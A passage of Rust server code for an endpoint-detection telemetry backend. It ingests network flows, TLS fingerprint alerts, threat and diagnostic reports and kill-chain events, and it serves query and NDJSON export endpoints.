    // Store in structured telemetry store
    store.add_flows(&batch.machine_id, &batch.flows);

    for flow in &batch.flows {
        // Fingerprint rules are flow-stateful (Suricata flowbits): pass the
        // connection endpoints so a client-JA3 flag only arms the paired
        // server-JA3S rule on the same flow.
        let tls_flow = crate::firewall_rules::TlsFlowView {
            ja3: flow.ja3.as_deref(),
            ja3s: flow.ja3s.as_deref(),
            src_ip: flow.src_ip.as_str(),
            src_port: flow.src_port,
            dst_ip: flow.dst_ip.as_str(),
            dst_port: flow.dst_port,
            protocol: flow.protocol.as_str(),
        };
        if let Some((kind, hash, hit)) = tls_lookup(&tls_flow) {
            // Inbound JA3S flows record the local ephemeral port in dst_port and the remote
            // server in src_ip:src_port. Resolve the true remote peer before emitting alerts.
            let (remote_ip, remote_port) = if kind == "JA3S"
                && flow.dst_port >= 49152
                && flow.src_port > 0
                && flow.src_port < 49152
            {
                (flow.src_ip.as_str(), flow.src_port)
            } else {
                (flow.dst_ip.as_str(), flow.dst_port)
            };
            if remote_ip == "127.0.0.1" || remote_ip == "::1" || remote_ip.starts_with("127.") {
                continue;
            }
            let remote = format!("{remote_ip}:{remote_port}");
            let rule_name = if hit.rule_name.starts_with("Server.") {
                hit.rule_name.clone()
            } else {
                format!("Server.{}", hit.rule_name)
            };
            emit_server_rule_alert(
                store,
                events,
                &batch.machine_id,
                flow.pid,
                &flow.process_name,
                &flow.process_name,
                "",
                &remote,
                &rule_name,
                0.85,
                vec![format!("{kind}:{hash}"), format!("Dst:{remote}")],
                format!(
                    "Matched malicious {kind} fingerprint ({}) -> {remote}",
                    hit.rule_name
                ),
                serde_json::json!({
                    "kind": kind,
                    "hash": hash,
                    "rule_name": hit.rule_name,
                    "dst_ip": remote_ip,
                    "dst_port": remote_port,
                    "hostname": flow.hostname,
                }),
            );
        }
    }

    // Log sample flows in EventLog (at most 5 to avoid flooding)
    for flow in batch.flows.iter().take(5) {
        let mut detail_str = format!(
            "{}:{} -> {}:{} ({})",
            flow.src_ip, flow.src_port, flow.dst_ip, flow.dst_port, flow.protocol
        );
        if let Some(ref dns) = flow.dns_query {
            detail_str.push_str(&format!(" dns={dns}"));
        }
        if let Some(ref u) = flow.url {
            detail_str.push_str(&format!(" url={u}"));
        }

        events.add(Event {
            seq: 0,
            time: Utc::now(),
            kind: "edr_flow".to_string(),
            session: None,
            client: Some(format!("PID:{}", flow.pid)),
            verdict: Some("flow".to_string()),
            file: Some(format!("{} (PID:{})", flow.process_name, flow.pid)),
            size: None,
            ms: None,
            items: None,
            threat: flow
                .url
                .clone()
                .or_else(|| flow.dns_query.clone())
                .or_else(|| flow.hostname.clone()),
            detail: Some(detail_str),
            sha256: None,
            message: Some(format!("Host:{}", batch.machine_id)),
            origin_type: Some("EDR-Network".to_string()),
        });
    }

    serde_json::json!({
        "status": "ok",
        "ingested": count
    })
}

/// Handler for POST /api/v1/edr/telemetry/threat and POST /api/v1/edr/report
pub async fn handle_edr_telemetry_threat(
    State(app): State<Arc<AppState>>,
    ClientIp(client_ip): ClientIp,
    EdrVersion(edr_version): EdrVersion,
    Json(report): Json<ThreatReport>,
) -> impl IntoResponse {
    app.edr_telemetry.record_machine_presence_versioned(
        &report.machine_id,
        client_ip.as_deref(),
        None,
        None,
        edr_version.as_deref(),
    );
    app.edr_telemetry.add_threat(&report);

    app.events.add(Event {
        seq: 0,
        time: Utc::now(),
        kind: "edr_threat".to_string(),
        session: None,
        client: Some(format!("PID:{}", report.pid.unwrap_or(0))),
        verdict: Some("malicious".to_string()),
        file: Some(report.file_name.clone()),
        size: None,
        ms: None,
        items: None,
        threat: Some(report.detection.clone()),
        detail: Some(format!(
            "source:{} path:{}",
            report.source, report.original_path
        )),
        sha256: Some(report.sha256.clone()),
        message: None,
        origin_type: Some("EDR-Threat".to_string()),
    });

    Json(serde_json::json!({
        "status": "ok",
        "need_sample": false,
        "message": "Threat recorded by Multron Server"
    }))
}

/// Handler for POST /api/v1/edr/telemetry/report
pub async fn handle_edr_telemetry_report(
    State(app): State<Arc<AppState>>,
    ClientIp(client_ip): ClientIp,
    EdrVersion(edr_version): EdrVersion,
    Json(payload): Json<serde_json::Value>,
) -> impl IntoResponse {
    let machine_id = payload
        .get("machine_id")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_string();
    let stored = ingest_system_report(&app.edr_telemetry, &app.events, &payload);
    let local_ip = report_local_ip(&payload);
    let payload_version = payload_first_str(&payload, &["edr_version"]);
    app.edr_telemetry.record_machine_presence_versioned(
        &machine_id,
        client_ip.as_deref(),
        local_ip.as_deref(),
        payload_first_str(&payload, &["hostname"]).as_deref(),
        edr_version.as_deref().or(payload_version.as_deref()),
    );
    Json(stored)
}

fn payload_first_str(payload: &serde_json::Value, keys: &[&str]) -> Option<String> {
    keys.iter().find_map(|k| {
        payload
            .get(*k)
            .and_then(|v| v.as_str())
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_string)
    })
}

/// Cleaned LAN IP from a flow source address (loopback/unspecified ignored).
pub(crate) fn clean_local_ip(ip: &str) -> Option<String> {
    first_public_local_ip(ip)
}

/// LAN IP field carried by a diagnostic report payload, when present.
pub(crate) fn report_local_ip(payload: &serde_json::Value) -> Option<String> {
    payload_first_str(
        payload,
        &["local_ip", "ip_address", "host_ip", "ip", "ipv4"],
    )
}

/// Records a system diagnostic report (full SQLite persistence + AGENT_KEEPALIVE SysOp
/// + live feed). Shared by the dashboard's /api/v1/edr/telemetry/report and public /api/v1/edr/telemetry/system.
pub fn ingest_system_report(
    store: &EdrTelemetryStore,
    events: &EventLog,
    payload: &serde_json::Value,
) -> serde_json::Value {
    let stored = store.add_system_report(payload);
    if !stored.machine_id.trim().is_empty() {
        crate::app_stats::record_ping(
            "openedr-cloud",
            &format!("mid:{}", stored.machine_id.trim()),
        );
    }
    let local_ip = report_local_ip(payload);
    let edr_version = payload_first_str(payload, &["edr_version"]);
    store.record_machine_presence_versioned(
        &stored.machine_id,
        None,
        local_ip.as_deref(),
        non_empty_trimmed(Some(&stored.hostname)).as_deref(),
        edr_version.as_deref(),
    );
    let keepalive_detail = format!(
        "hostname={} os={} processes={} rootkit_findings={}",
        stored.hostname,
        stored.os_version,
        stored.monitored_processes_count,
        stored.rootkit_findings_count
    );
    store.add_edr_events(
        &stored.machine_id,
        &[EdrEventRecord {
            timestamp: stored.timestamp,
            time_iso: stored.time_iso.clone(),
            event_type: "AGENT_KEEPALIVE".to_string(),
            pid: 0,
            process_name: "edrsvc.exe".to_string(),
            exe_path: String::new(),
            details: Some(keepalive_detail.clone()),
            raw: serde_json::json!({
                "hostname": stored.hostname,
                "os_version": stored.os_version,
                "monitored_processes_count": stored.monitored_processes_count,
                "rootkit_findings_count": stored.rootkit_findings_count,
            }),
        }],
    );

    events.add(Event {
        seq: 0,
        time: Utc::now(),
        kind: "edr_report".to_string(),
        session: None,
        client: Some(stored.machine_id.clone()),
        verdict: Some("info".to_string()),
        file: Some("System Diagnostic Report".to_string()),
        size: None,
        ms: None,
        items: None,
        threat: None,
        detail: Some(format!(
            "System diagnostic report from {} ({keepalive_detail})",
            stored.machine_id
        )),
        sha256: None,
        message: None,
        origin_type: Some("EDR-Diagnostic".to_string()),
    });

    serde_json::json!({
        "status": "ok",
        "report_id": stored.id,
        "need_sample": false,
        "message": "Diagnostic report received"
    })
}

/// Handler for POST /api/v1/edr/upload/:sha256 (sample upload)
pub async fn handle_edr_upload(
    State(app): State<Arc<AppState>>,
    AxumPath(sha256): AxumPath<String>,
    body: axum::body::Bytes,
) -> impl IntoResponse {
    let len = body.len();
    app.events.add(Event {
        seq: 0,
        time: Utc::now(),
        kind: "edr_threat".to_string(),
        session: None,
        client: None,
        verdict: Some("malicious".to_string()),
        file: Some(format!("Sample Upload ({len} bytes)")),
        size: Some(len as i64),
        ms: None,
        items: None,
        threat: Some("Sample.Received".to_string()),
        detail: Some(format!("Received uploaded sample {sha256}")),
        sha256: Some(sha256.clone()),
        message: None,
        origin_type: Some("EDR-Sample".to_string()),
    });

    Json(serde_json::json!({
        "status": "ok",
        "sha256": sha256,
        "bytes_received": len
    }))
}

/// Handler for GET /api/v1/edr/telemetry/stats
pub async fn handle_get_edr_stats(State(app): State<Arc<AppState>>) -> impl IntoResponse {
    Json(app.edr_telemetry.get_stats())
}

/// Handler for GET /api/v1/edr/telemetry/behaviors
pub async fn handle_get_edr_behaviors(
    State(app): State<Arc<AppState>>,
    Query(query): Query<TelemetryQuery>,
) -> axum::response::Response {
    let limit = query.limit.unwrap_or(100).min(500);
    let store = Arc::clone(&app.edr_telemetry);
    match tokio::task::spawn_blocking(move || {
        store.get_behaviors(limit, query.risk.as_deref(), query.q.as_deref())
    })
    .await
    {
        Ok(items) => Json(serde_json::json!({
            "total": items.len(),
            "behaviors": items
        }))
        .into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

/// Handler for GET /api/v1/edr/telemetry/flows
pub async fn handle_get_edr_flows(
    State(app): State<Arc<AppState>>,
    Query(query): Query<TelemetryQuery>,
) -> axum::response::Response {
    let limit = query.limit.unwrap_or(200).min(1000);
    let store = Arc::clone(&app.edr_telemetry);
    match tokio::task::spawn_blocking(move || store.get_flows(limit, query.q.as_deref())).await {
        Ok(items) => Json(serde_json::json!({
            "total": items.len(),
            "flows": items
        }))
        .into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

/// Handler for GET /api/v1/edr/telemetry/threats
pub async fn handle_get_edr_threats(
    State(app): State<Arc<AppState>>,
    Query(query): Query<TelemetryQuery>,
) -> axum::response::Response {
    let limit = query.limit.unwrap_or(100).min(500);
    let store = Arc::clone(&app.edr_telemetry);
    match tokio::task::spawn_blocking(move || store.get_threats(limit)).await {
        Ok(items) => Json(serde_json::json!({
            "total": items.len(),
            "threats": items
        }))
        .into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

// ------------------------------------------------------------------ kill chains
// Unknown-process kill chain events from OpenEDR clients in training mode
// (owlyshield_predict/src/killchain_upload.rs): each distinct event shape once, with
// how often it occurred, merged across machines. Kept for good, like the rest of the
// EDR history; the kill chain trainer reads them back with the export below.

/// Decompressed size a kill chain upload may have.
pub const KILLCHAIN_MAX_JSON_BYTES: u64 = 64 * 1024 * 1024;
/// Decompressed size a raw EDR telemetry batch may have.
pub const EVENTS_MAX_JSON_BYTES: u64 = 128 * 1024 * 1024;
/// Records / repeat counts one upload may carry.
const KILLCHAIN_MAX_ITEMS: usize = 20_000;

fn decode_body_bounded(body: &[u8], brotli: bool, max_bytes: u64) -> Result<Vec<u8>, String> {
    use std::io::Read;
    let mut out = Vec::new();
    let limit = max_bytes + 1;
    let n = if brotli {
        brotli_decompressor::Decompressor::new(body, 4096)
            .take(limit)
            .read_to_end(&mut out)
            .map_err(|e| format!("brotli decompression failed: {e}"))?
    } else {
        body.take(limit)
            .read_to_end(&mut out)
            .map_err(|e| e.to_string())?
    };
    if n as u64 > max_bytes {
        return Err(format!(
            "upload larger than {} MB decompressed",
            max_bytes / (1024 * 1024)
        ));
    }
    Ok(out)
}

#[derive(Debug, Deserialize)]
pub struct KillchainRecord {
    pub key: String,
    #[serde(default)]
    pub date: String,
    #[serde(default)]
    pub time: String,
    #[serde(default)]
    pub exe: String,
    #[serde(default)]
    pub event: String,
    #[serde(default)]
    pub details: String,
    #[serde(default)]
    pub raw: serde_json::Value,
    #[serde(default = "one")]
    pub count: u64,
}

fn one() -> u64 {
    1
}

#[derive(Debug, Deserialize)]
pub struct KillchainBatch {
    #[serde(default)]
    pub machine_id: String,
    #[serde(default)]
    pub records: Vec<KillchainRecord>,
    #[serde(default)]
    pub counts: std::collections::BTreeMap<String, u64>,
}

/// A client key: 16 lowercase hex digits.
fn valid_killchain_key(k: &str) -> bool {
    k.len() == 16
        && k.bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

/// The request body as JSON bytes: brotli-decoded when `brotli`, never more than
/// `KILLCHAIN_MAX_JSON_BYTES` (a decompression bomb stops there).
pub fn killchain_body(body: &[u8], brotli: bool) -> Result<Vec<u8>, String> {
    decode_body_bounded(body, brotli, KILLCHAIN_MAX_JSON_BYTES)
}

/// The raw EDR events body as JSON bytes: brotli-decoded when `brotli`, bounded by `EVENTS_MAX_JSON_BYTES`.
pub fn decode_events_body(body: &[u8], brotli: bool) -> Result<Vec<u8>, String> {
    decode_body_bounded(body, brotli, EVENTS_MAX_JSON_BYTES)
}

/// Records a lossless batch of raw EDR & SysOps events into persistent SQLite storage.
pub fn ingest_edr_events(
    store: &EdrTelemetryStore,
    events: &EventLog,
    batch: &EdrEventBatch,
) -> serde_json::Value {
    if !batch.machine_id.trim().is_empty() {
        crate::app_stats::record_ping("openedr-cloud", &format!("mid:{}", batch.machine_id.trim()));
    }
    store.record_machine_presence(&batch.machine_id, None, None, None);
    let ingested = store.add_edr_events(&batch.machine_id, &batch.events);
    let mut hips_prompts: Vec<serde_json::Value> = Vec::new();
    for rec in &batch.events {
        evaluate_server_edr_event(store, events, &batch.machine_id, rec);
        if let Some(hit) = crate::kc_hips::score_event(
            rec.pid,
            &rec.event_type,
            rec.details.as_deref().unwrap_or(""),
            &rec.raw,
        ) {
            let sha256 = raw_first_str(
                &rec.raw,
                &["/hashes/sha256", "/process/imageFile/hash", "/file/hash"],
            );
            let target = raw_first_str(
                &rec.raw,
                &[
                    "/file/abstractPath",
                    "/file/rawPath",
                    "/file/path",
                    "/registry/abstractPath",
                    "/registry/rawPath",
                    "/target/imageFile/abstractPath",
                ],
            );
            let target_str = if !target.is_empty() {
                target
            } else {
                rec.details.as_deref().unwrap_or(rec.event_type.as_str())
            };
            let indicators = vec![
                format!("Event:{}", rec.event_type),
                format!("ZDist:{:.1}/{:.1}", hit.z_dist, hit.threshold),
                format!("OOV:{}", hit.oov_count),
            ];
            let emitted = emit_server_rule_alert(
                store,
                events,
                &batch.machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                &rec.event_type,
                "Server.HIPS.UnknownBehavior",
                0.60,
                indicators.clone(),
                hit.reason.clone(),
                serde_json::json!({
                    "event_type": rec.event_type,
                    "target": target_str,
                    "z_dist": hit.z_dist,
                    "threshold": hit.threshold,
                    "oov_count": hit.oov_count,
                    "confidence": hit.confidence,
                }),
            );
            if emitted && hips_prompts.len() < 5 {
                hips_prompts.push(serde_json::json!({
                    "pid": rec.pid,
                    "process_name": rec.process_name,
                    "exe_path": rec.exe_path,
                    "event_type": rec.event_type,
                    "target": target_str,
                    "confidence": hit.confidence,
                    "reason": hit.reason,
                    "indicators": indicators,
                }));
            }
        }
    }
    for rec in batch
        .events
        .iter()
        .filter(|r| r.event_type.starts_with("AGENT_"))
    {
        let msg = rec.details.as_deref().unwrap_or("");
        events.add(Event {
            seq: 0,
            time: Utc::now(),
            kind: "edr_sysop".to_string(),
            session: None,
            client: Some(batch.machine_id.clone()),
            verdict: Some(if rec.event_type == "AGENT_ERROR" {
                "error".to_string()
            } else {
                "info".to_string()
            }),
            file: Some(rec.event_type.clone()),
            size: None,
            ms: None,
            items: None,
            threat: None,
            detail: if msg.is_empty() {
                None
            } else {
                Some(msg.to_string())
            },
            sha256: None,
            message: Some(format!(
                "[EDR:SysOp] {} ({}) {}",
                rec.event_type, batch.machine_id, msg
            )),
            origin_type: Some("EDR-SysOp".to_string()),
        });
    }
    let mut resp = serde_json::json!({
        "status": "ok",
        "ingested": ingested
    });
    if !hips_prompts.is_empty() {
        resp["hips_prompts"] = serde_json::Value::Array(hips_prompts);
    }
    resp
}

impl EdrTelemetryStore {
    /// Merges a kill chain upload into the history. Err when there is no history
    /// database (the data is not kept in memory) or the write failed.
    pub fn ingest_killchain(&self, batch: &KillchainBatch) -> Result<(u64, u64), String> {
        let db = self.db.as_ref().ok_or("no EDR telemetry database")?;
        if batch.records.len() + batch.counts.len() > KILLCHAIN_MAX_ITEMS {
            return Err(format!(
                "more than {KILLCHAIN_MAX_ITEMS} items in one upload"
            ));
        }
        let machine = batch.machine_id.chars().take(128).collect::<String>();
        if !machine.trim().is_empty() {
            crate::app_stats::record_ping("openedr-cloud", &format!("mid:{}", machine.trim()));
        }
        self.record_machine_presence(&machine, None, None, None);
        let records: Vec<crate::edr_db::KillchainRow> = batch
            .records
            .iter()
            .filter(|r| valid_killchain_key(&r.key))
            .map(|r| {
                // The stored event is an edrsvc log line, so the trainer reads exported
                // rows exactly like its local unknown_killchain_*.jsonl files.
                let line = serde_json::json!({
                    "date": r.date,
                    "time": r.time,
                    "exe": r.exe,
                    "event": r.event,
                    "details": r.details,
                    "raw": r.raw,
                    "machine_id": machine,
                });
                let search = crate::edr_db::killchain_search_text(
                    &r.key, &machine, &r.exe, &r.event, &r.details, &r.raw,
                );
                crate::edr_db::KillchainRow {
                    key: r.key.clone(),
                    count: r.count.max(1),
                    data: line.to_string(),
                    date: r.date.chars().take(16).collect(),
                    time: r.time.chars().take(32).collect(),
                    event_type: r.event.clone(),
                    exe: r.exe.clone(),
                    search,
                }
            })
            .collect();
        let counts: Vec<(String, u64)> = batch
            .counts
            .iter()
            .filter(|(k, _)| valid_killchain_key(k))
            .map(|(k, c)| (k.clone(), *c))
            .collect();
        let (new, merged, added_events) = db
            .merge_killchain(&machine, &Utc::now().to_rfc3339(), &records, &counts)
            .map_err(|e| e.to_string())?;
        if let Ok(mut kc) = self.killchain_cache.write() {
            kc.shapes = kc.shapes.saturating_add(new);
            kc.events = kc.events.saturating_add(added_events);
            kc.machines_dirty = true;
        }
        Ok((new, merged))
    }

    /// (distinct event shapes, events they stand for); zeros without a database.
    pub fn killchain_totals(&self) -> (u64, u64) {
        let Some(db) = self.db.as_ref() else {
            return (0, 0);
        };
        let is_archive = crate::config::is_archive();
        if let Ok(kc) = self.killchain_cache.read() {
            let fresh = !is_archive
                || kc
                    .refreshed_at
                    .is_some_and(|t| t.elapsed() < Duration::from_secs(30));
            if fresh {
                return (kc.shapes, kc.events);
            }
        }
        match db.killchain_totals() {
            Ok((shapes, events)) => {
                if let Ok(mut kc) = self.killchain_cache.write() {
                    kc.shapes = shapes;
                    kc.events = events;
                    kc.refreshed_at = Some(Instant::now());
                }
                (shapes, events)
            }
            Err(_) => self
                .killchain_cache
                .read()
                .map(|kc| (kc.shapes, kc.events))
                .unwrap_or((0, 0)),
        }
    }

    /// Browses/filters kill chain event shapes for dashboard display and inspection.
    pub fn get_killchain_records(
        &self,
        limit: usize,
        machine: Option<&str>,
        event_type: Option<&str>,
        q: Option<&str>,
    ) -> Result<Vec<StoredKillchainEvent>, String> {
        let db = self.db.as_ref().ok_or("no EDR telemetry database")?;
        let mach = machine.map(str::trim).filter(|s| !s.is_empty());
        let et = event_type.map(str::trim).filter(|s| !s.is_empty());
        let search = q.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
        db.killchain_records(limit, mach, et, search.as_deref())
            .map_err(|e| e.to_string())
    }

    /// Streams kill chain event lines into `w` over an independent read-only DB connection.
    pub fn stream_export_killchain_to(
        &self,
        machine: Option<&str>,
        event_type: Option<&str>,
        q: Option<&str>,
        limit: Option<usize>,
        w: &mut dyn std::io::Write,
    ) -> Result<u64, String> {
        let db = self.db.as_ref().ok_or("no EDR telemetry database")?;
        let mach = machine.map(str::trim).filter(|s| !s.is_empty());
        let et = event_type.map(str::trim).filter(|s| !s.is_empty());
        let search = q.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
        let cap = limit.filter(|&n| n > 0);
        let mut write_err: Option<std::io::Error> = None;
        let n = db
            .stream_export_killchain(mach, et, search.as_deref(), cap, |line| {
                if let Err(e) = w.write_all(line) {
                    write_err = Some(e);
                    return Err(());
                }
                Ok(())
            })
            .map_err(|e| e.to_string())?;
        if let Some(e) = write_err {
            return Err(e.to_string());
        }
        Ok(n)
    }

    /// Every stored kill chain event as JSON lines (see `EdrDb::export_killchain`),
    /// or one machine's own chain when `machine` is given
    /// (`EdrDb::export_killchain_machine`).
    #[cfg(test)]
    pub fn export_killchain(&self, machine: Option<&str>) -> Result<(Vec<u8>, u64), String> {
        let mut out = Vec::new();
        let n = self.stream_export_killchain_to(machine, None, None, None, &mut out)?;
        Ok((out, n))
    }

    /// Machines that uploaded kill chain events (see `EdrDb::killchain_machines`).
    pub fn killchain_machines(&self) -> Result<Vec<serde_json::Value>, String> {
        let db = self.db.as_ref().ok_or("no EDR telemetry database")?;
        let is_archive = crate::config::is_archive();
        if let Ok(kc) = self.killchain_cache.read() {
            let fresh = !kc.machines_dirty
                && (!is_archive
                    || kc
                        .refreshed_at
                        .is_some_and(|t| t.elapsed() < Duration::from_secs(30)));
            if fresh {
                return Ok(kc.machines.clone());
            }
        }
        let rows = db.killchain_machines().map_err(|e| e.to_string())?;
        let formatted = format_killchain_machines(rows);
        if let Ok(mut kc) = self.killchain_cache.write() {
            kc.machines = formatted.clone();
            kc.machines_dirty = false;
            kc.refreshed_at = Some(Instant::now());
        }
        Ok(formatted)
    }
}

struct ChunkWriter {
    tx: tokio::sync::mpsc::Sender<Result<axum::body::Bytes, std::io::Error>>,
    buf: Vec<u8>,
}

impl ChunkWriter {
    const CHUNK_BYTES: usize = 128 * 1024;

    fn new(tx: tokio::sync::mpsc::Sender<Result<axum::body::Bytes, std::io::Error>>) -> Self {
        Self {
            tx,
            buf: Vec::with_capacity(Self::CHUNK_BYTES),
        }
    }

    fn send_chunk(&mut self) -> std::io::Result<()> {
        if self.buf.is_empty() {
            return Ok(());
        }
        let chunk = axum::body::Bytes::from(std::mem::replace(
            &mut self.buf,
            Vec::with_capacity(Self::CHUNK_BYTES),
        ));
        self.tx
            .blocking_send(Ok(chunk))
            .map_err(|_| std::io::Error::new(std::io::ErrorKind::BrokenPipe, "client disconnected"))
    }
}

impl std::io::Write for ChunkWriter {
    fn write(&mut self, data: &[u8]) -> std::io::Result<usize> {
        if self.buf.len() + data.len() > Self::CHUNK_BYTES && !self.buf.is_empty() {
            self.send_chunk()?;
        }
        if data.len() >= Self::CHUNK_BYTES {
            self.tx
                .blocking_send(Ok(axum::body::Bytes::copy_from_slice(data)))
                .map_err(|_| {
                    std::io::Error::new(std::io::ErrorKind::BrokenPipe, "client disconnected")
                })?;
        } else {
            self.buf.extend_from_slice(data);
        }
        Ok(data.len())
    }

    fn flush(&mut self) -> std::io::Result<()> {
        self.send_chunk()
    }
}

fn safe_export_suffix(s: &str) -> String {
    s.chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '-' || *c == '_')
        .take(64)
        .collect()
}

fn ndjson_stream_response(
    file_stem: String,
    gzip: bool,
    producer: impl FnOnce(&mut dyn std::io::Write) -> Result<(), String> + Send + 'static,
) -> axum::response::Response {
    let (tx, rx) = tokio::sync::mpsc::channel::<Result<axum::body::Bytes, std::io::Error>>(16);
    tokio::task::spawn_blocking(move || {
        let err_tx = tx.clone();
        let mut writer = ChunkWriter::new(tx);
        let res = if gzip {
            let mut gz = flate2::write::GzEncoder::new(writer, flate2::Compression::fast());
            match producer(&mut gz) {
                Ok(()) => match gz.finish() {
                    Ok(mut inner) => std::io::Write::flush(&mut inner).map_err(|e| e.to_string()),
                    Err(e) => Err(e.to_string()),
                },
                Err(e) => Err(e),
            }
        } else {
            producer(&mut writer)
                .and_then(|()| std::io::Write::flush(&mut writer).map_err(|e| e.to_string()))
        };
        if let Err(e) = res {
            let _ = err_tx.blocking_send(Err(std::io::Error::new(std::io::ErrorKind::Other, e)));
        }
    });
    let ext = if gzip { "jsonl.gz" } else { "jsonl" };
    let ctype = if gzip {
        "application/gzip"
    } else {
        "application/x-ndjson"
    };
    let disp = format!("attachment; filename=\"{file_stem}.{ext}\"");
    let stream = futures_util::stream::unfold(rx, |mut rx| async move {
        rx.recv().await.map(|item| (item, rx))
    });
    let body = axum::body::Body::from_stream(stream);
    axum::response::Response::builder()
        .status(axum::http::StatusCode::OK)
        .header(axum::http::header::CONTENT_TYPE, ctype)
        .header(axum::http::header::CONTENT_DISPOSITION, disp)
        .header(axum::http::header::CACHE_CONTROL, "no-store")
        .header(axum::http::header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        .body(body)
        .unwrap_or_else(|e| {
            (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response()
        })
}

#[derive(Debug, Deserialize)]
pub struct KillchainListQuery {
    pub limit: Option<usize>,
    pub machine: Option<String>,
    pub event_type: Option<String>,
    pub q: Option<String>,
}

#[derive(Debug, Deserialize)]
pub struct KillchainExportQuery {
    /// One machine's kill chain (its `machine_id`); all machines merged when absent.
    pub machine: Option<String>,
    pub event_type: Option<String>,
    pub q: Option<String>,
    pub limit: Option<usize>,
    pub gzip: Option<bool>,
}

/// Handler for GET /api/v1/edr/telemetry/killchain
pub async fn handle_get_killchain(
    State(app): State<Arc<AppState>>,
    Query(query): Query<KillchainListQuery>,
) -> axum::response::Response {
    let limit = query.limit.unwrap_or(200).min(5000);
    let store = Arc::clone(&app.edr_telemetry);
    let mach = query.machine;
    let et = query.event_type;
    let q = query.q;
    match tokio::task::spawn_blocking(move || {
        store.get_killchain_records(limit, mach.as_deref(), et.as_deref(), q.as_deref())
    })
    .await
    {
        Ok(Ok(items)) => Json(serde_json::json!({
            "total": items.len(),
            "records": items
        }))
        .into_response(),
        Ok(Err(e)) => (axum::http::StatusCode::SERVICE_UNAVAILABLE, e).into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

/// Handler for GET /api/v1/edr/telemetry/killchain/stats
pub async fn handle_get_killchain_stats(
    State(app): State<Arc<AppState>>,
) -> axum::response::Response {
    let store = Arc::clone(&app.edr_telemetry);
    match tokio::task::spawn_blocking(move || store.killchain_totals()).await {
        Ok((shapes, events)) => {
            Json(serde_json::json!({ "shapes": shapes, "events": events })).into_response()
        }
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

/// Handler for GET /api/v1/edr/telemetry/killchain/machines: the machines that
/// uploaded kill chain events, with their counts, upload times, and bound IPs.
pub async fn handle_get_killchain_machines(
    State(app): State<Arc<AppState>>,
) -> axum::response::Response {
    let store = Arc::clone(&app.edr_telemetry);
    let result = tokio::task::spawn_blocking(move || {
        let rows = store.killchain_machines()?;
        let endpoints = store.machines();
        let mut out = Vec::with_capacity(rows.len());
        for mut row in rows {
            let mid = row
                .get("machine_id")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            if let Some(ep) = endpoints
                .iter()
                .find(|m| m.machine_id.eq_ignore_ascii_case(&mid))
            {
                row["ip"] = serde_json::json!(ep.ip);
                row["local_ip"] = serde_json::json!(ep.local_ip);
                row["hostname"] = serde_json::json!(ep.hostname);
                row["edr_version"] = serde_json::json!(ep.edr_version);
                if let Some(obj) = row.as_object_mut() {
                    obj.entry("ip_summary")
                        .or_insert_with(|| serde_json::json!(machine_ip_summary(ep)));
                }
            }
            out.push(row);
        }
        Ok::<_, String>(out)
    })
    .await;
    match result {
        Ok(Ok(rows)) => Json(serde_json::json!({ "machines": rows })).into_response(),
        Ok(Err(e)) => (axum::http::StatusCode::SERVICE_UNAVAILABLE, e).into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

/// Handler for GET /api/v1/edr/telemetry/machines: every endpoint machine id bound
/// to the IP address(es) its telemetry arrived from.
pub async fn handle_get_edr_machines(State(app): State<Arc<AppState>>) -> axum::response::Response {
    let store = Arc::clone(&app.edr_telemetry);
    match tokio::task::spawn_blocking(move || store.machines()).await {
        Ok(rows) => Json(serde_json::json!({ "machines": rows })).into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

#[derive(Debug, Deserialize)]
pub struct EdrEventsQuery {
    pub limit: Option<usize>,
    pub event_type: Option<String>,
    pub machine_id: Option<String>,
    pub sysops: Option<bool>,
    pub q: Option<String>,
}

#[derive(Debug, Deserialize)]
pub struct EdrEventsExportQuery {
    pub event_type: Option<String>,
    pub machine_id: Option<String>,
    pub q: Option<String>,
    pub limit: Option<usize>,
    pub gzip: Option<bool>,
}

/// Handler for POST /api/v1/edr/telemetry/events (dashboard route; supports Brotli & plain JSON).
pub async fn handle_edr_telemetry_events(
    State(app): State<Arc<AppState>>,
    ClientIp(client_ip): ClientIp,
    headers: axum::http::HeaderMap,
    body: axum::body::Bytes,
) -> axum::response::Response {
    let brotli = headers
        .get("content-encoding")
        .and_then(|v| v.to_str().ok())
        .is_some_and(|v| v.eq_ignore_ascii_case("br") || v.eq_ignore_ascii_case("brotli"));
    let edr_version = edr_version_from_headers(&headers);
    let store = Arc::clone(&app.edr_telemetry);
    let events = Arc::clone(&app.events);
    let res = tokio::task::spawn_blocking(move || {
        let json = decode_events_body(&body, brotli)
            .map_err(|e| (axum::http::StatusCode::BAD_REQUEST, e))?;
        let batch: EdrEventBatch = serde_json::from_slice(&json).map_err(|e| {
            (
                axum::http::StatusCode::BAD_REQUEST,
                format!("bad JSON: {e}"),
            )
        })?;
        store.record_machine_presence_versioned(
            &batch.machine_id,
            client_ip.as_deref(),
            None,
            None,
            edr_version.as_deref(),
        );
        Ok::<_, (axum::http::StatusCode, String)>(ingest_edr_events(&store, &events, &batch))
    })
    .await;
    match res {
        Ok(Ok(v)) => Json(v).into_response(),
        Ok(Err((st, e))) => {
            (st, Json(serde_json::json!({"status": "error", "error": e}))).into_response()
        }
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

